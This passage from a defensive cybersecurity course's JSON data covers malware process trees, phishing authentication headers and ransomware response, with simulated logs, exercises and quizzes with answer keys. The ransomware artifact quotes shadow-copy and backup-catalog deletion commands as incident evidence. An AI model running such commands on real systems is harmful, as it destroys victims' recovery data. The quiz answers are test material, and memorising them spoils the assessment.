            "fix": "The flaw is matching PROCESS NAME as the trigger: operators run deletions through renamed binaries, scripts, WMI methods or LOLBins; the durable signal is the ARGUMENT PATTERN (delete shadows /all, delete catalog) plus behavioral context (mass file modification, backup-catalog access), with the process name as one corroborating signal. The broken assumption is that the standard binaries are the only path. Fix: alert on command-line patterns and file telemetry, then tune against the noise the broader match creates."
          },
          "intro": "<p><strong>Malware</strong> is classified by how it spreads and what it does once inside: <strong>Trojans</strong> disguise themselves as normal files, <strong>Worms</strong> self-spread across networks, <strong>RATs</strong> give attackers interactive remote control, and <strong>Loaders/Droppers</strong> fetch second-stage payloads. Reading process trees (like Sysmon Event ID 1) exposes malware behavior even when filenames look innocent.</p>",
          "explain": "<div class=\"explain\"><h4>Core malware families</h4><ul><li><strong>Trojan</strong>: pretends to be something harmless (like <code>invoice_scan.pdf.exe</code>) to trick a user into running it.</li><li><strong>Worm</strong>: spreads automatically across networks by exploiting vulnerabilities or weak credentials without user clicks.</li><li><strong>RAT (Remote Access Trojan)</strong>: opens a hidden backdoor for interactive commands, file theft, and screen capture.</li><li><strong>Loader / Dropper</strong>: small first-stage malware whose job is to download and launch bigger payloads (like ransomware or stealers).</li><li><strong>Rootkit</strong>: hides processes, files, or network sockets deep in the OS to evade detection.</li></ul><h4>Reading a Windows Sysmon process tree</h4><p>Look at <strong>ParentImage -> Image</strong> chains. A PDF invoice launching PowerShell or <code>cmd.exe</code>, dropping a fake <code>svchost32.exe</code> in <code>AppData</code>, and adding a Registry <code>Run</code> key for persistence is a clear infection chain. Real <code>svchost.exe</code> lives in <code>C:\\Windows\\System32</code>, never in user folders.</p><h4>Common traps</h4><ul><li>Killing the malware process without deleting its Registry <code>Run</code> key or scheduled task means it comes right back at next login.</li></ul></div>",
          "simple": {
            "title": "Kill chain",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">DROPPER</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">PERSIST</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">C2</text></svg>"
          },
          "artifact": {
            "caption": "Sysmon excerpt, host WS-4412 (UTC)",
            "type": "log",
            "body": "EventID=1  ProcessCreate  2026-12-24T03:11:02Z\nParentImage: C:/Users/rlee/Downloads/invoice_scan.pdf.exe\nImage:       C:/Users/rlee/AppData/Roaming/svchost32.exe\n<span class=\"cm\"># fake system name, user-writable dir, double extension</span>\n\nEventID=3  NetworkConnect  03:11:09Z\nsvchost32.exe -&gt; 185.220.101.44:443   <span class=\"cm\"># periodic beacon</span>\n\n<span class=\"hl\">EventID=13 RegistrySet  03:11:10Z\nTargetObject: HKCU/Software/Microsoft/Windows/CurrentVersion/Run/OneDriveSync\nDetails: C:/Users/rlee/AppData/Roaming/svchost32.exe</span>",
            "notes": "<p><span class=\"an\">Read</span>The chain reads: user-executed dropper → payload in a user-writable path borrowing a system name → external beacon → <strong>Run-key persistence</strong>. Kill the process without removing the <code>Run</code> value and it returns at next logon.</p>"
          },
          "diagram": {
            "title": "Typical intrusion chain in five steps",
            "svg": "<svg viewBox=\"0 0 720 180\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"70\" width=\"115\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"77\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">phish / iso exe</text><text x=\"77\" y=\"108\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">initial access</text><line x1=\"135\" y1=\"95\" x2=\"165\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"165,95 155,90 155,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"165\" y=\"70\" width=\"115\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"222\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">payload in</text><text x=\"222\" y=\"108\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">%APPDATA%</text><line x1=\"280\" y1=\"95\" x2=\"310\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"310,95 300,90 300,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"310\" y=\"70\" width=\"115\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"367\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Run key</text><text x=\"367\" y=\"108\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">persistence</text><line x1=\"425\" y1=\"95\" x2=\"455\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"455,95 445,90 445,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"455\" y=\"70\" width=\"115\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"512\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">C2 beacon</text><text x=\"512\" y=\"108\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">:443 egress</text><line x1=\"570\" y1=\"95\" x2=\"600\" y2=\"95\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"600,95 590,90 590,100\" fill=\"hsl(217 32% 30%)\"/><rect x=\"600\" y=\"70\" width=\"100\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"650\" y=\"92\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">lateral /</text><text x=\"650\" y=\"108\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">exfil</text></svg>"
          },
          "recall": "Classify malware by behavior (trojan, worm, RAT, loader). Watch unusual parent-child process trees and remove persistence, not just the running process.",
          "quiz": [
            {
              "q": "Which artifact event is persistence, and what happens if you only terminate the process?",
              "o": [
                "EventID=3; the beacon stops and the infection dies with it",
                "EventID=13; the Run key respawns svchost32.exe at next logon",
                "EventID=1; the parent re-executes on a timer",
                "None; user-writable payloads cannot persist"
              ],
              "a": 1,
              "why": "The HKCU Run value re-launches the binary every logon; remediation must delete it, not just the process.",
              "d": {
                "0": "EventID 3 is the beacon; evidence of C2, not persistence; killing the process does stop the beacon until the next logon, which is the trap the question dangles. The question asks what OUTLIVES the process.",
                "2": "EventID 1 is the dropper's one-time execution; its parent, invoice_scan.pdf.exe, does not re-run on any timer. Distinguish execution events from registration events.",
                "3": "User-writable locations persist perfectly well; AppData is where MOST commodity persistence lives precisely because it needs no admin rights. The flat 'cannot' is false."
              }
            },
            {
              "q": "One host is infected; twelve more are within the hour, with no user interaction anywhere. Classification?",
              "o": [
                "Trojan; the doubling rate indicates successful social engineering",
                "Worm; propagation without user action is the defining behavior",
                "RAT; interactive control spreads laterally through shared drives",
                "Loader; stage-2 downloads spread via network shares"
              ],
              "a": 1,
              "why": "Self-propagation without user action defines the worm class; trojans and RATs need a user or an operator at the wheel.",
              "d": {
                "0": "Trojans need a user to execute the masquerading payload on EVERY host; 'no user interaction anywhere' is the discriminating fact, and social engineering is the opposite of absent users.",
                "2": "RATs are operator-driven and interactive; twelve silent infections in an hour with nobody at the wheel does not fit the class, and shared drives are a worm's mechanism, not a RAT's defining one.",
                "3": "Loaders FETCH stages; they do not propagate; and network-share spreading without user action is the worm's signature behavior. The loader would still need something to move it."
              }
            },
            {
              "q": "Why do attackers run powershell.exe, wmic.exe and certutil.exe instead of custom binaries?",
              "o": [
                "They bypass the need for initial access entirely",
                "Signed, trusted binaries blend into normal operations; living-off-the-land avoids dropping detectable files",
                "They execute at kernel privilege by default",
                "They are excluded from EDR telemetry licensing"
              ],
              "a": 1,
              "why": "Abusing trusted, signed tools hides among normal admin work; custom binaries are additional artifacts defenders can fingerprint.",
              "d": {
                "0": "LOLBin abuse does not bypass initial access; initial access ALREADY happened (the archive); the question is why stage two wears a trusted binary. Keep the kill-chain stages separate.",
                "2": "Standard LOLBins run as the invoking user's privilege, not kernel; and kernel execution is irrelevant to the blending-in advantage. The option's claim is doubly wrong.",
                "3": "Signed Microsoft binaries generate full EDR telemetry; licensing exclusion is invented. The advantage is BLENDING, which the correct option names directly."
              }
            },
            {
              "q": "The artifact's beacon leaves for 185.220.101.44:443. The netsec firewall lesson claimed egress filtering 'actually disrupts C2 beacons from already-compromised hosts'. Use this artifact to make that claim precise: which property of THIS beacon does a default-allow egress policy hide, and which egress posture would have made it stand out?",
              "o": [
                "The beacon's encryption; an egress rule that decrypts 443 would expose it",
                "Its periodicity and the fact that a workstation has business with an unknown destination at all; a default-deny egress posture with per-destination permits turns first contact with an unknown IP into a logged, alertable exception instead of silence",
                "The beacon's port; blocking outbound 443 stops all C2",
                "The beacon's protocol; blocking outbound UDP would have caught it"
              ],
              "a": 1,
              "why": "Under default-allow egress, every flow looks alike; under default-deny with named destinations, the allowlist IS the signal and an unknown destination becomes an event. That is the precise mechanism behind the firewall lesson's claim; egress filtering converts beaconing from invisible background into policy exceptions.",
              "d": {
                "0": "TLS interception is an inspection project, not an egress policy; and this beacon's telling properties (destination plus periodicity) are visible in flow metadata without decrypting anything. Stay at the layer the firewall lesson operates on.",
                "2": "Blocking all outbound 443 breaks the business, and the malware would simply move ports; flexible C2 is standard tradecraft. The control is WHO may speak to WHOM, not which port everyone uses.",
                "3": "The artifact says TCP to 443; a UDP block aims at the wrong protocol, and protocol-level blocks are exactly as blunt as port-level ones. Read the artifact's proto field."
              }
            }
          ]
        },
        {
          "id": "phishing",
          "title": "Phishing & social engineering",
          "mins": 11,
          "puzzle": {
            "q": "A user forwards a suspicious email. Your gateway shows: spf=pass, dkim=pass, dmarc=pass for header.from=ceo.corp.io. The body asks the AP clerk to update a vendor's bank details by 17:00. A junior analyst writes 'headers are clean, it's legitimate; process it.' The clerk replies to the address and the money vanishes. One header field, visible in the raw source, would have warned them; which, and why did passing authentication guarantee nothing?",
            "hint": "Authentication proves the domain authorized the SENDER. Read the Reply-To.",
            "answer": "The Reply-To on a different domain: the attacker (or a compromised mailbox) sent authenticated mail but set the harvest-and-reply address elsewhere, so every response; including the bank-detail confirmation; flowed to the attacker. Authentication headers verify INFRASTRUCTURE, not INTENT: BEC rides legitimate, passing mail precisely because the request, not the transport, is the attack. The control that catches it is out-of-band verification, never stricter headers."
          },
          "analogy": {
            "model": "Email authentication is the tamper-seal on a prescription bottle: it proves the pharmacy sealed this bottle and nobody swapped the pills in transit; SPF, DKIM and DMARC are three layers of that seal.",
            "breaks": "The seal says nothing about whether the PRESCRIPTION is right; a perfectly sealed bottle can hold a fraudulent prescription, which is BEC: authentic sender, malicious request. And the analogy has no model for the FORGER's move of getting the pharmacist's own seal (a compromised executive mailbox) put on the attacker's instructions; authentication happily passes."
          },
          "practice": {
            "worked": "Read the artifact header block as three independent checks: SPF fail; 203.0.113.77 is not authorized to send for corp-billing.com; dkim=none; nothing cryptographically vouches for the content; dmarc=fail with p=none; alignment failed but the policy asks for no action, so the message DELIVERED anyway. Then the social layer: Reply-To payroll.dept@billing-portal.co differs from the visible From domain, urgency deadline 17:00 today, landing-page certificate issued yesterday. Narrate which check is technical, which is behavioral, and why the gateway needed all of them.",
            "step2": "You may add ONE header-level control to the gateway today. Which DMARC policy change, and what does it stop; and name one legitimate mail flow you must migrate FIRST to avoid breakage.",
            "step2sol": "Move from p=none toward p=quarantine (then p=reject) for your own domains: failed alignment stops landing in inboxes. The migration prerequisite: read the aggregate (rua) reports first and bring legitimate third-party senders; payroll vendors, CRM, marketing; into alignment, exactly the staged rollout the lesson prescribes.",
            "step3": "DMARC enforcement is staged. Finish the program: for (a) lookalike domains, (b) BEC bank-detail changes, (c) post-click credential compromise; state the control and the evidence it leaves.",
            "step3sol": "(a) Defensive registrations plus user training on the lookalike tells (rn for m, hyphenated additions, fresh certificates); evidence is the registered-domain list and the report-button telemetry. (b) Out-of-band verification via a previously known number, codified in the AP process; evidence is the verification log attached to each change. (c) The incident response: reset password, revoke sessions and tokens, check MFA re-enrollment AND mailbox forwarding rules; evidence is the remediation ticket showing the forwarding sweep, because forwarding is the persistence that outlives a password reset.",
            "blank": "Blank slate: your domain has DMARC p=none and finance reports three wire-fraud attempts this quarter. Write the hardening plan; the DMARC rollout stages with exit criteria per stage, the process controls for payment changes, and the two metrics you report; that reaches p=reject within two quarters without breaking legitimate senders."
          },
          "critique": {
            "brief": "A teammate deploys this gateway rule to 'catch BEC'. It blocks some phishing and misses the expensive kind. Find the conceptual flaw.",
            "code": "# gateway rule: flag external mail that LOOKS like executives\nif header.from matches /(ceo|cfo|payroll)@.*/ and sender_ip not in [corp ranges]:\n    prepend subject \"[EXTERNAL LOOKALIKE]\"\nelif spf == pass and dmarc == pass:\n    <span class=\"err\">mark trusted  # authentication passed - low risk</span>",
            "fix": "The flaw is the elif branch: treating passing authentication as LOW RISK inverts the BEC reality; attacker-controlled or compromised mailboxes pass SPF/DKIM/DMARC perfectly, and the expensive fraud arrives inside authenticated mail with no link to sandbox and no lookalike domain. The broken assumption is that authentication measures intent. Fix: authentication gates the TECHNICAL checks; process risk (payment changes, W-2 requests, urgency) needs content-and-process rules; flag unsolicited payment-detail changes from any sender, including fully authenticated ones."
          },
          "intro": "<p><strong>Phishing</strong> uses social engineering (urgency, authority, or trust) to trick people into clicking malicious links, opening attachments, or wiring money. Three DNS-based email controls help stop spoofed domains: <strong>SPF</strong>, <strong>DKIM</strong>, and <strong>DMARC</strong>. Even when all three pass, lookalike domains and compromised accounts can still slip through.</p>",
          "explain": "<div class=\"explain\"><h4>Email authentication in plain English</h4><ul><li><strong>SPF (Sender Policy Framework)</strong>: a DNS TXT record listing which mail server IPs are allowed to send mail for a domain.</li><li><strong>DKIM (DomainKeys Identified Mail)</strong>: attaches a cryptographic signature to each email so receivers can verify it came from the domain and was not altered in transit.</li><li><strong>DMARC</strong>: ties SPF and DKIM to the visible <code>From:</code> header (alignment) and tells receivers what to do on failure: <code>p=none</code> (monitor), <code>p=quarantine</code> (spam folder), or <code>p=reject</code> (block).</li></ul><h4>Why phish still passes SPF/DKIM/DMARC</h4><p>If an attacker registers a lookalike domain (like <code>corp-billing.com</code> instead of <code>corp.io</code>), they control its DNS and can make SPF, DKIM, and DMARC all pass cleanly! That is why defenders also look for newly registered domains, mismatched <code>Reply-To</code> headers, urgent payment requests, and suspicious links.</p><h4>Common traps</h4><ul><li>Never rely on 'SPF/DKIM/DMARC = pass' alone as proof an email is safe; check the actual sender domain carefully.</li></ul></div>",
          "simple": {
            "title": "Sender auth",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">EMAIL</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">DMARC</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">INBOX</text></svg>"
          },
          "artifact": {
            "caption": "suspicious message: auth results + headers",
            "type": "log",
            "body": "Authentication-Results: mx.corp.io; spf=fail (domain of\n  corp-billing.com does not designate 203.0.113.77 as permitted sender)\n  <span class=\"err\">dkim=none</span> dmarc=fail (p=none) header.from=corp-billing.com\nFrom: \"Corp Payroll\" &lt;payroll@corp-billing.com&gt;\nReply-To: <span class=\"err\">payroll.dept@billing-portal.co</span>\nSubject: URGENT - verify W-2 details before 17:00 today\n\nBody: click hxxps://corp-billing.com/verify (resolves to 203.0.113.77,\n  TLS cert issued yesterday to billing-portal.co)",
            "notes": "<p><span class=\"an\">Read</span>Three independent tells: <strong>SPF fail</strong> (sending IP not authorized), <strong>no DKIM</strong>, and a <strong>Reply-To on a different domain</strong>; the harvest-and-reply pattern. DMARC <code>p=none</code> means failure is logged, not acted on, so the message landed anyway.</p>"
          },
          "recall": "SPF checks sending IPs, DKIM signs the message, DMARC enforces alignment. Lookalike domains can pass all three, so inspect domain spelling and Reply-To headers.",
          "quiz": [
            {
              "q": "Which artifact field most directly explains why the message reached the inbox despite failing authentication?",
              "o": [
                "spf=fail; the IP is unknown to corp-billing.com",
                "dmarc=fail (p=none); the policy requests no action, so failure is logged rather than blocked",
                "dkim=none; unsigned mail is always delivered",
                "The Reply-To mismatch, which bypasses MX lookups"
              ],
              "a": 1,
              "why": "With p=none the receiver quarantines or rejects nothing; p=quarantine or p=reject is what turns failure into action.",
              "d": {
                "0": "spf=fail is one of the three failures; informative, but the question asks what let the message DELIVER despite failing, and that is the policy's choice to do nothing. Failure plus p=none equals delivery.",
                "2": "Unsigned mail is not 'always delivered'; many receivers filter it; and in this artifact the deciding factor is the DMARC policy, which the artifact shows acting on nothing.",
                "3": "The Reply-To mismatch is a harvest pattern, not a delivery mechanism; MX lookups happen before and regardless of Reply-To. The mismatch explains the SCAM's mechanics, not the inbox placement."
              }
            },
            {
              "q": "A BEC email asks an AP clerk to change a vendor's bank details; no link, no attachment, and it passes SPF/DKIM/DMARC. Which control catches it?",
              "o": [
                "Stricter DMARC alignment on the executive's domain",
                "Out-of-band verification of bank-detail changes via a previously known phone number",
                "URL rewriting and sandbox detonation of all attachments",
                "Disabling HTML rendering in the mail client"
              ],
              "a": 1,
              "why": "BEC abuses process trust, not infrastructure; authentication passes because the sender is real. Process verification is the countermeasure.",
              "d": {
                "0": "Tighter DMARC would change nothing; the message passes authentication honestly, and alignment is satisfied. BEC lives entirely inside the passing case; that is its economics.",
                "2": "URL rewriting and sandboxing target LINKS; this attack has none. Deploying link controls against a linkless fraud is the category error the question is built on.",
                "3": "HTML rendering is irrelevant; the fraud works in plain text. The control must verify the REQUEST against the relationship, not render the message more safely."
              }
            },
            {
              "q": "A user reports entering credentials on a fake page 20 minutes ago. First correct actions?",
              "o": [
                "Wipe and reimage the laptop before touching the account",
                "Reset the password, revoke active sessions and tokens, check for MFA changes and forwarding rules",
                "Block the sender's domain at the mail gateway only",
                "Wait for authentication logs to confirm compromise before changing anything"
              ],
              "a": 1,
              "why": "Assume harvested creds are in use: rotate, terminate sessions, and check persistence settings like forwarding and MFA re-enrollment.",
              "d": {
                "0": "Reimaging destroys evidence and addresses a hypothetical endpoint compromise while the KNOWN compromise is the credentials; assumption inversion, and the wrong first move.",
                "2": "Blocking the sender domain stops FUTURE mail from one address while the attacker is already inside the account with harvested credentials; persistence first, sender hygiene second.",
                "3": "Waiting for log confirmation cedes the attacker the window to set forwarding rules and enroll devices; assume compromise and rotate; the logs will confirm what you already suspect."
              }
            },
            {
              "q": "The artifact notes the phishing landing page serves 'TLS cert issued yesterday to billing-portal.co'; meaning the browser shows a padlock. From l1 crypto/TLS: what does a valid certificate actually prove, and what does it NOT prove here?",
              "o": [
                "A valid cert proves the site is legitimate, since CAs vet every domain they issue for",
                "A valid cert proves the holder controlled the domain at issuance and the channel is encrypted; it says nothing about intent: CAs perform no legitimacy review, which is why an attacker can obtain a free certificate for their lookalike domain in minutes",
                "A valid cert proves the domain is older than 90 days, since Let's Encrypt only renews established sites",
                "A valid cert proves the page contains no malicious code, since content is signed by the CA"
              ],
              "a": 1,
              "why": "Certificate issuance is domain-control validation plus encryption; identity of the CLAIM, never judgment of the CLAIMANT. The padlock on a phishing page is expected, not reassuring; the lesson's tells (fresh issuance, lookalike domain) exploit exactly this gap between cryptographic identity and human trust.",
              "d": {
                "0": "CAs do not vet legitimacy; domain-validation certificates require only proving control of the domain, which the attacker has by definition. 'Since CAs vet' is the assumption the phishing industry is built on.",
                "2": "Certificate age is not a validity property; 90-day certificates are routinely reissued for legitimate sites too, and the attacker can hold theirs just as long. Freshness is a SOFT tell at best.",
                "3": "CAs never sign page CONTENT; TLS protects the channel in transit; any content, malicious or not, flows inside it untouched. Confusing transport integrity with content integrity is the l1 mistake this question targets."
              }
            }
          ]
        },
        {
          "id": "ransomware",
          "title": "Ransomware & extortion economics",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's HELP_DECRYPT.txt states: 'Files encrypted with AES-256; key wrapped with RSA-2048.' A manager reads it and says: 'AES-256 is strong; so our data is safe as long as we never pay, right? We just wait for a decryptor.' Two facts in the same artifact break his reasoning. Name both.",
            "hint": "The strength of the cipher governs nothing about WHO holds the key; and read the event log lines.",
            "answer": "First, the AES key is wrapped with the ATTACKERS' RSA-2048 public key; no one without the private key, sold with the decryptor, can unwrap it, so 'waiting for a decryptor' means paying or a lucky law-enforcement recovery. Second, the vssadmin/wbadmin deletion lines show local recovery state was deliberately destroyed, removing the free path entirely. Cipher strength was never the defensive property; backup isolation and credential hygiene are."
          },
          "analogy": {
            "model": "Double extortion is a mugging that photographs your wallet's contents before locking it in a box: pay the mugger and you get the box back; but the photos (your data) stay in his camera either way, and he can sell prints forever.",
            "breaks": "A mugger works alone and locally; ransomware operators are businesses with affiliates, SLAs and leak sites; 'paying' is a commercial transaction with a counterparty who may deliver an incomplete decryptor or vanish. And the wallet metaphor hides the INFRASTRUCTURE angle: the mugger got into your house through a door you left broken (the unpatched VPN), and will return through it unless it is fixed; the photos were never the whole business."
          },
          "practice": {
            "worked": "Read the artifact as the incident commander: .lck renames across finance share files mean encryption COMPLETED; discovery is late. vssadmin delete shadows /all /quiet and wbadmin delete catalog prove deliberate destruction of local recovery. The note's leak-site threat means exfiltration likely PRECEDED encryption. Narrate the response order and why each step precedes the next: contain, preserve evidence, assess backups, decide on negotiation; never restore in place.",
            "step2": "You have verified offline immutable backups from 11/20 are intact. You only need to state the three credential actions that must complete BEFORE any restore begins, and why the third is done twice.",
            "step2sol": "Isolate and rebuild clean (no restore into a compromised domain); rotate ALL credentials the attacker could hold; user, service, and domain secrets; rotate krbtgt twice, because the second rotation invalidates the ticket material forged from the hash captured before the first rotation's replication converged. Skipping the double rotation hands the attacker valid forged tickets into the rebuilt domain.",
            "step3": "Credentials are rotated and the clean segment is built. Finish the recovery: order these and justify; (a) restore data from the 11/20 backups; (b) verify backup integrity against known-good hashes; (c) monitor for re-infection; (d) patch the VPN CVE and add MFA.",
            "step3sol": "(b) first; restoring unverified backups into a clean domain can resurrect the intrusion. (a) second, in stages with monitoring. (c) continuous; re-infection detection during staged recovery catches residual footholds. (d) in parallel with (b); closing the entry vector is not 'recovery phase', it is recurrence prevention, and it belongs on the critical path before the domain reconnects broadly.",
            "blank": "Blank slate: your org has backups on a NAS domain-joined with cached credentials and no restore tests in 3 years. Write the resilience program; the 3-2-1-1-0 target state, the isolation architecture, the restore-test cadence with evidence, and the detection rules for the PREPARATION phase; that the board can fund, with the cost of each control next to the downtime it prevents."
          },
          "critique": {
            "brief": "A teammate proposes this 'ransomware detection rule' for the SIEM. It fires at the right moment; which is the problem. Find the conceptual flaw.",
            "code": "# ransomware detection\nif event 4663 mass file-modify rate &gt; 500 files/min on fileserver:\n    alert(severity=1, msg=\"ransomware encryption in progress\")\n# comment: \"catches encryption as it starts - fast response\" ",
            "fix": "The flaw is the detection POINT: mass file modification IS the encryption; by the time this fires, shadows are deleted, exfiltration is done, and the negotiation clock started. The broken assumption is that fast response to encryption beats earlier detection. Fix: tune coverage for the PREPARATION phase; shadow-copy deletion commands, backup-catalog access, unusual SMB egress, new admin logons; so the incident is won while the operator is still quiet, and keep the encryption rule as the last-resort backstop."
          },
          "intro": "<p>Modern <strong>ransomware</strong> rarely just encrypts files. Most groups practice <strong>double extortion</strong>: they silently steal sensitive data first, delete local recovery snapshots (like Windows Shadow Copies via <code>vssadmin</code>), and then encrypt servers so they can threaten both downtime and public data leaks.</p>",
          "explain": "<div class=\"explain\"><h4>How modern ransomware attacks unfold</h4><ol><li><strong>Initial access &amp; lateral movement</strong>: attackers enter via phishing, stolen VPN/RDP credentials, or unpatched edge devices, then spread to file servers and domain controllers.</li><li><strong>Exfiltration first</strong>: before encrypting anything, they copy finance, HR, and customer files off-site for leak leverage.</li><li><strong>Kill recovery</strong>: they run commands like <code>vssadmin delete shadows</code> or wipe online backups so you cannot easily roll back.</li><li><strong>Hybrid encryption</strong>: they encrypt each file quickly with a symmetric key (like AES-256), then lock that key with the attacker's RSA public key. Without the attacker's private key, you cannot decrypt it.</li></ol><h4>What actually beats ransomware</h4><p><strong>Immutable, offline backups</strong> (backups that even a compromised domain admin cannot delete or encrypt), tested restores, strong MFA, and network segmentation. Paying a ransom never guarantees full recovery and does not delete stolen data.</p><h4>Common traps</h4><ul><li>Waiting until 500 files/minute are already being encrypted is too late; detect earlier stages like credential dumping, bulk exfiltration, and shadow-copy deletion.</li></ul></div>",
          "simple": {
            "title": "3-2-1-1-0",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">COPIES</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">OFFLINE</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">TESTED</text></svg>"
          },
          "artifact": {
            "caption": "fileserver S:/ evidence at discovery",
            "type": "log",
            "body": "S:/finance&gt; dir /b\nHELP_DECRYPT.txt\nFY2026_Q4_forecast.xlsx.<span class=\"hl\">lck</span>\nvendors_master.xlsx.lck\npayroll_december.xlsx.lck\n\n# HELP_DECRYPT.txt (excerpt)\nFiles encrypted with AES-256; key wrapped with RSA-2048.\nPay 0.35 BTC within 72h or data is published on our leak site.\n\n# Windows Security eventlog (same window)\n<span class=\"err\">4688  vssadmin delete shadows /all /quiet</span>\n<span class=\"err\">4688  wbadmin delete catalog -quiet</span>",
            "notes": "<p><span class=\"an\">Read</span>The <code>.lck</code> renames show encryption finished before discovery; <code>vssadmin delete shadows</code> proves the operator <strong>destroyed local shadow copies</strong>; on-host recovery is gone, leaving only external backups. The leak-site note is a claim to verify, not a fact to trust.</p>"
          },
          "recall": "Ransomware steals data first, kills shadow copies, then encrypts. Offline immutable backups and early-stage detection beat trying to decrypt after the fact.",
          "quiz": [
            {
              "q": "What do the two 4688 lines in the artifact tell you about recovery options?",
              "o": [
                "Backups ran successfully just before encryption began",
                "Local shadow copies and backup catalogs were deleted; local restore paths are gone",
                "The attackers encrypted the event log itself",
                "The AES-256 keys were stored in the deleted catalog"
              ],
              "a": 1,
              "why": "vssadmin/wbadmin deletion is deliberate destruction of recovery state; the remaining options are external backups or negotiation.",
              "d": {
                "0": "Backups did not run; the log shows DELETION commands, the opposite of backup activity. Reading the 4688 lines as success is the error the artifact is built to catch.",
                "2": "The event log records the attackers running the deletion commands; encrypting the log itself would appear differently (and they generally preserve logs until exfiltration completes). Attribution of the lines matters.",
                "3": "AES keys are generated per-victim at encryption time and wrapped with RSA; they were never stored in a backup catalog. The option invents a key-management story the note contradicts."
              }
            },
            {
